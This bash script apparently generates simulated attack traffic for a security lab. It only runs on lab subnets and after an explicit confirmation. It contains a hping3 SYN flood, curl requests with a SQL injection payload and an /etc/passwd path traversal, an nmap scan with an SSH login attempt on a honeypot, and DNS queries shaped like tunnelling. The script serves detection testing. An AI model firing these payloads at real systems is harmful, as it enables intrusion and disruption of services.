#!/usr/bin/env bash
# Lab 02-10 traffic generator - ONLY against the lab's own hosts. Run on ATK1 (outside) or PC1 (inside).
#   sudo LAB_ATTACK_CONFIRM=yes ./attack-traffic.sh synflood|webattacks|honeyprobe   (on ATK1)
#   LAB_ATTACK_CONFIRM=yes ./attack-traffic.sh dnstunnel|fpdownload                  (on PC1)
set -euo pipefail

WEB1=172.16.50.10
HONEY1=172.16.50.20
DNS_OUT=203.0.113.53
UPDATE_SRV=198.51.100.80

[[ "${LAB_ATTACK_CONFIRM:-}" == "yes" ]] || { echo "Set LAB_ATTACK_CONFIRM=yes (lab-owned targets only)." >&2; exit 2; }
grep -Eq 'inet (203\.0\.113\.|10\.0\.10\.)' <<<"$(ip -4 addr)" || { echo "Not on a lab subnet - refusing." >&2; exit 3; }

case "${1:-}" in
  synflood)
    # 3000 SYNs as fast as possible to port 80, spoofing nothing (source = ATK1)
    hping3 -S -p 80 --faster -c 3000 "${WEB1}" || true ;;
  webattacks)
    curl -s -o /dev/null -w "sqli %{http_code}\n" "http://${WEB1}/item?id=1%20UNION%20SELECT%20user,pass%20FROM%20users" || true
    curl -s -o /dev/null -w "traversal %{http_code}\n" --path-as-is "http://${WEB1}/static/../../../../etc/passwd" || true
    curl -s -o /dev/null -w "scanner-ua %{http_code}\n" -A "sqlmap/1.8 (lab)" "http://${WEB1}/" || true ;;
  honeyprobe)
    nmap -sS -Pn -p 21,22,23,80,3306 "${HONEY1}" || true
    ssh -o BatchMode=yes -o ConnectTimeout=5 -o StrictHostKeyChecking=no "admin@${HONEY1}" true || true ;;
  dnstunnel)
    # 30 TXT queries with 52-character random labels - the shape of DNS tunnelling, without any payload
    for _ in $(seq 1 30); do
      label=$(head -c 200 /dev/urandom | tr -dc 'a-z0-9' | head -c 52)
      dig +short +tries=1 +time=1 TXT "${label}.t.example.net" "@${DNS_OUT}" >/dev/null || true
      sleep 1
    done ;;
  fpdownload)
    curl -s -o /dev/null -w "update %{http_code}\n" "http://${UPDATE_SRV}/updates/agent-setup.exe" || true ;;
  *)
    echo "usage: $0 synflood|webattacks|honeyprobe|dnstunnel|fpdownload" >&2; exit 1 ;;
esac
